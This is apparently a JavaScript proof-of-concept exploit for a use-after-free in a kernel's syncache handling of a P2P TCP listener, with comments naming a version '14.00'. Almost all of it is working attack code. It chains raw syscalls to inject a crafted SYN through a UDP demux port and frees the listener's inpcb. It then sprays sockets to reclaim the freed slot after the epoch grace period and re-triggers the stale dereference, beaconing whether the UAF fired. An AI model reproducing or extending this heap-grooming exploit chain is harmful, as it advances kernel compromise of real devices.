// S1 P2P syncache UAF — confirmation oracle (SURVIVABLE, no corruption, iterable with no reboot).
// Bug: syncache entry keeps an unreferenced pointer to the listener inpcb at sc+0x98. Closing the
// listener frees that inpcb; a later duplicate SYN makes syncache_respond deref sc+0x98.
//   - freed slot NOT reused: inp_socket==NULL -> rip respond bails silently (no SYN-ACK).
//   - freed slot reused by a LIVE tcp_inpcb: respond follows inp->inp_socket -> emits a SYN-ACK
//     back to our UDP source port. A SYN-ACK received AFTER the listener is closed == UAF fired.
// Path (all ungated, sockets confirmed open on 14.00):
//   L1 = socket(AF_INET,10,0)+bind(127.0.0.1:P)+listen  -> P2P TCP listener (UDP demux at :3658)
//   inject = sendto(U, 127.0.0.1:3658, FF 87 + 20-byte TCP SYN(sport=S,dport=P))  -> syncache_add(L1)
//   close(L1) -> inpcb freed ; spray TCP sockets to reclaim the 0x1d8 tcp_inpcb slot
//   L2 relisten on P + resend same SYN -> syncache_respond on the STALE sc+0x98
// Beacons: S1. recv1 = baseline (listener alive). recv2 = the UAF oracle.

const S1_P = 0x5000;        // listener TCP port
const S1_S = 0x1234;        // injected SYN source port (!= P)
const S1_Q = 0x6001;        // our UDP source port (SYN-ACK beacon target)
const S1_P2PUDP = 3658;     // default P2P UDP demux port
const S1_DRAIN = 36;        // pre-free allocs to drain the LIFO allocbucket (kept open)
const S1_RECLAIM = 44;      // post-free allocs to serve the magazine and hit the freed slot
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const S1_SOCK_STREAM = 1, S1_DGRAM = 2, S1_MSG_DONTWAIT = 0x80;

function s1_sc(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function s1_sin(port) {
  const s = malloc(16);
  write8(s + 0, 16); write8(s + 1, AF_INET);
  write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 0x01); // 127.0.0.1
  return s;
}
function s1_inject_buf() {
  // FF 87 + TCP SYN(20): sport=S dport=P seq=const ack=0 doff=5 flags=SYN win=ffff csum=0
  const b = [0xff, 0x87,
    (S1_S >> 8) & 0xff, S1_S & 0xff, (S1_P >> 8) & 0xff, S1_P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0,
    0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length);
  for (let i = 0; i < b.length; i++) write8(p + i, b[i]);
  return { p, len: b.length };
}

let s1 = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const sinP = s1_sin(S1_P), sinQ = s1_sin(S1_Q), sinUdp = s1_sin(S1_P2PUDP);
  const inj = s1_inject_buf();
  const calls = [];
  let slot = 1;
  const push = (c) => { calls.push(c); return slot++; };

  // UDP beacon socket U bound to :Q
  const u = s1_sc(SYS_SOCKET, [AF_INET, S1_DGRAM, 0]); u.socket = true; push(u);
  const ubind = s1_sc(SYS_BIND, [0, sinQ, 16]);
  // L1 P2P listener
  const l1 = s1_sc(SYS_SOCKET, [AF_INET, 10, 0]); l1.socket = true; push(l1);
  const l1bind = s1_sc(SYS_BIND, [0, sinP, 16]);
  const l1lis = s1_sc(SYS_LISTEN, [0, 1]);
  const l1close = s1_sc(SYS_CLOSE, [0]);
  // injections + recvs on U
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = s1_sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinUdp, 16]);
  const ts1 = malloc(16); write64(ts1, 0); write64(ts1 + 8, 20000000);
  const rcv1 = s1_sc(SYS_RECVFROM, [0, rb1, 64, S1_MSG_DONTWAIT, 0, 0]);
  const inj2 = s1_sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinUdp, 16]);
  const ts2 = malloc(16); write64(ts2, 0); write64(ts2 + 8, 20000000);
  const rcv2 = s1_sc(SYS_RECVFROM, [0, rb2, 64, S1_MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];

  // sequence: U up, listener up, PRE-DRAIN allocbucket, inject1, recv1(baseline), close L1 (free to
  // magazine), POST-free spray (serve magazine -> random pop returns the freed slot), relisten, inject2.
  push(ubind); push(l1bind); push(l1lis);
  for (let i = 0; i < S1_DRAIN; i++) push(s1_sc(SYS_SOCKET, [AF_INET, 10, 0]));   // drain allocbucket (kept open)
  const sl_i1 = push(inj1); push(s1_sc(SYS_NANOSLEEP, [ts1, 0])); const sl_r1 = push(rcv1);
  const sl_cl = push(l1close);
  // inpcb free is EPOCH-DEFERRED: wait a grace period so the deferred uma_zfree actually returns the
  // pcb to the zone before we try to reclaim its slot.
  const tsEpoch = malloc(16); write64(tsEpoch, 0); write64(tsEpoch + 8, 150000000); // 150 ms
  push(s1_sc(SYS_NANOSLEEP, [tsEpoch, 0]));
  for (let i = 0; i < S1_RECLAIM; i++) push(s1_sc(SYS_SOCKET, [AF_INET, 10, 0]));  // reclaim: same inp shape
  const l2 = s1_sc(SYS_SOCKET, [AF_INET, 10, 0]); l2.socket = true; push(l2);
  const l2bind = s1_sc(SYS_BIND, [0, sinP, 16]);
  const l2lis = s1_sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);
  const sl_i2 = push(inj2); push(s1_sc(SYS_NANOSLEEP, [ts2, 0])); const sl_r2 = push(rcv2);
  const sl_live = push(s1_sc(SYS_GETPID, []));

  s1 = { sl_i1, sl_r1, sl_cl, sl_l2b, sl_i2, sl_r2, sl_live, rb1_off: rb1 - backing, rb2_off: rb2 - backing };
  return calls;
}

function s1_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function s1_hex(off, n) {
  let s = '';
  for (let i = 0; i < n; i++) s += (stage_view.getUint8(off + i)).toString(16).padStart(2, '0');
  return s;
}

function poc_main() {
  if (!s1) { beacon('S1', 'state missing'); flush_beacons(); return; }
  const r1 = s1_res(s1.sl_r1), r2 = s1_res(s1.sl_r2);
  beacon('S1', `inject1=${s1_res(s1.sl_i1)} recv1=${r1} ${r1 > 0 ? s1_hex(s1.rb1_off, Math.min(r1, 16)) : ''} close=${s1_res(s1.sl_cl)} l2bind=${s1_res(s1.sl_l2b)}`);
  flush_beacons();
  beacon('S1', `inject2=${s1_res(s1.sl_i2)} recv2=${r2} ${r2 > 0 ? s1_hex(s1.rb2_off, Math.min(r2, 16)) : ''} LIVE=${s1_res(s1.sl_live)}`);
  flush_beacons();
  beacon('S1', `VERDICT path=${r1 > 0 ? 'OK(listener SYN-ACK)' : 'NO-BASELINE(trigger/port wrong)'} UAF=${r2 > 0 ? 'FIRED(SYN-ACK after close => freed inpcb reused)' : 'silent(no reuse or bail)'}`);
  flush_beacons();
}
